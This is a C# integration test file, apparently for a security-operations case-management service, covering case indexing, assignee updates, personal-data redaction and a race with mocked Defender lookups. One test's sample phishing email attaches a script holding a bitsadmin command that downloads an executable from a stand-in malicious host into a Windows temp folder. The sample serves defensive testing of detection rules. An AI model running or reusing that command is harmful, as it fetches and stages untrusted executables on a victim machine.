    public async Task CaseIndex_ReplyToEqualsFrom_AllowsAssigneeUpdateAndIndexesLongAndFilePrefixedManualInput()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r8-edge-{Guid.NewGuid():N}.db");
        try
        {
            using var factory = CreateFactory(dbPath);
            using var adminClient = factory.CreateClient();
            adminClient.DefaultRequestHeaders.Add("X-Api-Key", AdminKey);

            // 1. Email with Reply-To == From must not fail on subsequent PATCH assignee update (INSERT ... ON CONFLICT DO UPDATE trigger)
            var eml =
                "From: same-sender@external-r8.example\r\n" +
                "Reply-To: same-sender@external-r8.example\r\n" +
                "To: employee@contoso.example\r\n" +
                "Subject: IT\r\n" +
                "Date: Tue, 29 Dec 2026 11:00:00 +0000\r\n" +
                "Message-ID: <same-rt@external-r8.example>\r\n" +
                "MIME-Version: 1.0\r\n" +
                "Content-Type: multipart/mixed; boundary=\"b1\"\r\n\r\n" +
                "--b1\r\nContent-Type: text/plain; charset=\"utf-8\"\r\n\r\n" +
                "Please run the attached script.\r\n" +
                "--b1\r\nContent-Type: application/octet-stream; name=\"drop.ps1\"\r\n" +
                "Content-Disposition: attachment; filename=\"drop.ps1\"\r\n\r\n" +
                "bitsadmin /transfer job https://evil-r8.example/a.exe C:\\Windows\\Temp\\a.exe\r\n" +
                "--b1--\r\n";

            var uploadResp = await adminClient.PostAsync(
                "/api/v1/artifacts/analyze",
                new StringContent(
                    JsonSerializer.Serialize(
                        new AnalyzeSampleRequest("same-rt.eml", Encoding.UTF8.GetBytes(eml), RunCyberbroHashLookup: false, RunPhishingInspection: false),
                        NineLivesJsonContext.Default.AnalyzeSampleRequest),
                    Encoding.UTF8,
                    "application/json"));
            Assert.Equal(HttpStatusCode.OK, uploadResp.StatusCode);
            var uploaded = JsonSerializer.Deserialize(await uploadResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.StaticArtifactAnalysisResult)!;

            // Updating assignee triggers WriteCaseAsync (INSERT ... ON CONFLICT DO UPDATE) and must succeed cleanly
            var patchResp = await adminClient.PatchAsync(
                $"/api/v1/cases/{uploaded.CaseId}",
                new StringContent(
                    JsonSerializer.Serialize(new UpdateCaseRequest(AssignedTo: "analyst@contoso.example"), NineLivesJsonContext.Default.UpdateCaseRequest),
                    Encoding.UTF8,
                    "application/json"));
            Assert.Equal(HttpStatusCode.OK, patchResp.StatusCode);

            // Redacting an email whose subject is "IT" must NOT corrupt "bitsadmin" in the attached script's MatchedIndicators
            var redactEmailResp = await adminClient.PostAsync(
                $"/api/v1/cases/{uploaded.CaseId}/redact-personal-data",
                new StringContent(JsonSerializer.Serialize(new RedactPersonalDataRequest("Privacy ticket #99"), NineLivesJsonContext.Default.RedactPersonalDataRequest), Encoding.UTF8, "application/json"));
            Assert.Equal(HttpStatusCode.OK, redactEmailResp.StatusCode);
            var redactedEmail = JsonSerializer.Deserialize(await redactEmailResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;
            var scriptArtifact = Assert.Single(redactedEmail.ArtifactAnalyses, a => a.FileName.EndsWith(".ps1", StringComparison.Ordinal));
            Assert.Contains(scriptArtifact.MatchedRules.SelectMany(r => r.MatchedIndicators), ind => ind.Contains("bitsadmin", StringComparison.OrdinalIgnoreCase));
            Assert.DoesNotContain(scriptArtifact.MatchedRules.SelectMany(r => r.MatchedIndicators), ind => ind.Contains("[Redacted]", StringComparison.Ordinal));

            // 2. Manual case starting with "file: " and carrying an identifier past 32,768 chars must be indexed AND redacted
            var longInput = "file: Patient MRN-77123\n" + new string('x', 40_000) + "\nSAR-8675309";
            var manualResp = await adminClient.PostAsync(
                "/api/v1/cases",
                new StringContent(
                    JsonSerializer.Serialize(new CreateCaseRequest("Manual file-prefixed note", longInput, null, "Low", false, false, false), NineLivesJsonContext.Default.CreateCaseRequest),
                    Encoding.UTF8,
                    "application/json"));
            Assert.Equal(HttpStatusCode.Created, manualResp.StatusCode);
            var manual = JsonSerializer.Deserialize(await manualResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;

            foreach (var term in new[] { "MRN-77123", "SAR-8675309" })
            {
                var found = JsonSerializer.Deserialize(
                    await (await adminClient.GetAsync($"/api/v1/cases/queue?status=all&q={term}")).Content.ReadAsStringAsync(),
                    NineLivesJsonContext.Default.CaseQueueResponse)!;
                Assert.Contains(found.Cases, c => c.CaseId == manual.CaseId);
            }

            var redactManual = JsonSerializer.Deserialize(
                await (await adminClient.PostAsync(
                    $"/api/v1/cases/{manual.CaseId}/redact-personal-data",
                    new StringContent(JsonSerializer.Serialize(new RedactPersonalDataRequest("Privacy ticket #100"), NineLivesJsonContext.Default.RedactPersonalDataRequest), Encoding.UTF8, "application/json"))).Content.ReadAsStringAsync(),
                NineLivesJsonContext.Default.InvestigationCase)!;
            Assert.Equal("[Personal details removed]", redactManual.RawInput);
            Assert.DoesNotContain("MRN-77123", redactManual.RawInput, StringComparison.Ordinal);

            var afterRedact = JsonSerializer.Deserialize(
                await (await adminClient.GetAsync("/api/v1/cases/queue?status=all&q=SAR-8675309")).Content.ReadAsStringAsync(),
                NineLivesJsonContext.Default.CaseQueueResponse)!;
            Assert.Equal(0, afterRedact.Total);
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    [Fact]
    public async Task Redaction_DuringInFlightDefenderLookups_PreventsLateResultsFromRestoringPersonalData()
    {
        var dbPath = Path.Combine(Path.GetTempPath(), $"nl-r8-race-{Guid.NewGuid():N}.db");
        try
        {
            var huntStarted = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
            var huntRelease = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
            var emailsStarted = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
            var emailsRelease = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);

            using var factory = CreateFactory(dbPath, services =>
            {
                services.RemoveAll<IDefenderClient>();
                services.AddSingleton<IDefenderClient>(new PausingDefenderClient(huntStarted, huntRelease, emailsStarted, emailsRelease));
            });

            using var adminClient = factory.CreateClient();
            adminClient.DefaultRequestHeaders.Add("X-Api-Key", AdminKey);

            var createResp = await adminClient.PostAsync(
                "/api/v1/cases",
                new StringContent(
                    JsonSerializer.Serialize(new CreateCaseRequest("Defender race case", "https://evil-race.example/login", null, "High", false, false, false), NineLivesJsonContext.Default.CreateCaseRequest),
                    Encoding.UTF8,
                    "application/json"));
            Assert.Equal(HttpStatusCode.Created, createResp.StatusCode);
            var created = JsonSerializer.Deserialize(await createResp.Content.ReadAsStringAsync(), NineLivesJsonContext.Default.InvestigationCase)!;

            // Start both Defender lookups and wait until both are paused mid-flight
            var huntTask = adminClient.PostAsync($"/api/v1/cases/{created.CaseId}/defender/hunt", null);
            var emailsTask = adminClient.PostAsync($"/api/v1/cases/{created.CaseId}/defender/emails", null);
            await Task.WhenAll(huntStarted.Task, emailsStarted.Task).WaitAsync(TimeSpan.FromSeconds(10));

            // Complete personal-data redaction while both Defender lookups are in flight
            var redactResp = await adminClient.PostAsync(
                $"/api/v1/cases/{created.CaseId}/redact-personal-data",
                new StringContent(JsonSerializer.Serialize(new RedactPersonalDataRequest("Privacy ticket #race"), NineLivesJsonContext.Default.RedactPersonalDataRequest), Encoding.UTF8, "application/json"));
            Assert.Equal(HttpStatusCode.OK, redactResp.StatusCode);

            // Release both late Defender lookups
            huntRelease.SetResult();
            emailsRelease.SetResult();
            var results = await Task.WhenAll(huntTask, emailsTask).WaitAsync(TimeSpan.FromSeconds(10));
            Assert.All(results, r => Assert.Equal(HttpStatusCode.OK, r.StatusCode));

            // Final stored case must have NO exposure sightings and NO email copies restored
            var finalJson = await (await adminClient.GetAsync($"/api/v1/cases/{created.CaseId}")).Content.ReadAsStringAsync();
            var finalCase = JsonSerializer.Deserialize(finalJson, NineLivesJsonContext.Default.InvestigationCase)!;
            Assert.Null(finalCase.Exposure);
            Assert.Null(finalCase.EmailCopies);
            foreach (var leaked in new[] { "victim.race@contoso.example", "LAPTOP-RACE01", "Late Sender", "Late Subject" })
            {
                Assert.DoesNotContain(leaked, finalJson, StringComparison.OrdinalIgnoreCase);
            }
        }
        finally
        {
            CleanupDb(dbPath);
        }
    }

    private sealed class PausingDefenderClient(
        TaskCompletionSource huntStarted,
        TaskCompletionSource huntRelease,
        TaskCompletionSource emailsStarted,
        TaskCompletionSource emailsRelease) : IDefenderClient
    {
        public bool IsEnabled => true;
        public bool CanRemoveEmails => false;

        public async Task<DefenderExposure> HuntAsync(InvestigationCase investigationCase, string actor, CancellationToken ct = default)
        {
            huntStarted.TrySetResult();
            await huntRelease.Task.WaitAsync(ct);
            var now = DateTimeOffset.UtcNow;
            return new DefenderExposure(now, actor, 30, 1, 1, false,
                [new DefenderSighting("Link in email", "LAPTOP-RACE01", "victim.race@contoso.example", "https://evil-race.example/login", 1, now, now)]);
        }

        public async Task<EmailCopies> FindEmailCopiesAsync(InvestigationCase investigationCase, string actor, CancellationToken ct = default)
        {
            emailsStarted.TrySetResult();
            await emailsRelease.Task.WaitAsync(ct);
            var now = DateTimeOffset.UtcNow;
            return new EmailCopies(now, actor, 30, false,
                [new EmailCopy("nmid-race", "victim.race@contoso.example", "Late Sender <late@evil-race.example>", "Late Subject", now, "Inbox", [EmailMatch.Link], true, true)]);
        }

        public Task<EmailMoveResult> MoveEmailsAsync(InvestigationCase investigationCase, IReadOnlyList<EmailCopy> copies, bool back, string reason, string actor) =>
            Task.FromResult(new EmailMoveResult(null, "Not supported"));

        public DefenderBlockOptionsResponse GetBlockOptions(InvestigationCase investigationCase) => new(30, 50, []);

        public Task<IReadOnlyList<DefenderIndicatorBlock>> BlockAsync(InvestigationCase investigationCase, IReadOnlyList<string> indicators, string reason, string actor, CancellationToken ct = default) =>
            Task.FromResult<IReadOnlyList<DefenderIndicatorBlock>>([]);

        public Task<string?> UnblockAsync(string indicatorId) => Task.FromResult<string?>(null);
    }

    private const string InspectOnlyKey = "r8-inspect-only-0123456789abcdef0123456";

    private static WebApplicationFactory<Program> CreateFactory(string dbPath, Action<IServiceCollection>? configureServices = null) =>
        new WebApplicationFactory<Program>().WithWebHostBuilder(builder =>
        {
            builder.ConfigureAppConfiguration((_, cfg) => cfg.AddInMemoryCollection(new Dictionary<string, string?>
            {
                ["Storage:SqliteConnectionString"] = $"Data Source={dbPath}",
                ["Storage:AuditLogExportPath"] = string.Empty,
                ["Security:SessionEncryptionKeyBase64"] = ValidSessionKey,
                ["Security:RequireHttpsCookies"] = "false",
                ["Security:EnableDevBootstrapAuth"] = "false",
                ["Saml2:Enabled"] = "false",
                ["Kasm:Enabled"] = "false",
                ["Neko:DryRunMode"] = "true",
                ["Cyberbro:Enabled"] = "false",
                ["Defender:ProtectedDomains:0"] = "contoso.example",
                ["Security:ApiKeys:0:Name"] = "r8-admin",
                ["Security:ApiKeys:0:Secret"] = AdminKey,
                ["Security:ApiKeys:0:Roles:0"] = NineLivesRoles.PlatformAdmin,
                ["Security:ApiKeys:1:Name"] = "r8-analyst",
                ["Security:ApiKeys:1:Secret"] = AnalystKey,
                ["Security:ApiKeys:1:Roles:0"] = NineLivesRoles.SocAnalyst,
                ["Security:ApiKeys:2:Name"] = "r8-viewer",
                ["Security:ApiKeys:2:Secret"] = ViewerKey,
                ["Security:ApiKeys:2:Roles:0"] = NineLivesRoles.SocViewer,
                ["Security:ApiKeys:3:Name"] = "r8-inspect-only",
                ["Security:ApiKeys:3:Secret"] = InspectOnlyKey,
                ["Security:ApiKeys:3:Roles:0"] = NineLivesRoles.SocAnalyst,
                ["Security:ApiKeys:3:Permissions:0"] = NineLivesPermissions.InspectUrl
            }));
            if (configureServices is not null)
            {
                builder.ConfigureServices(configureServices);
            }
        });

    private static void CleanupDb(string dbPath)
    {
        SqliteConnection.ClearAllPools();
        foreach (var suffix in new[] { "", "-wal", "-shm" })
        {
            if (File.Exists(dbPath + suffix))
            {
                File.Delete(dbPath + suffix);
            }
        }
    }
}
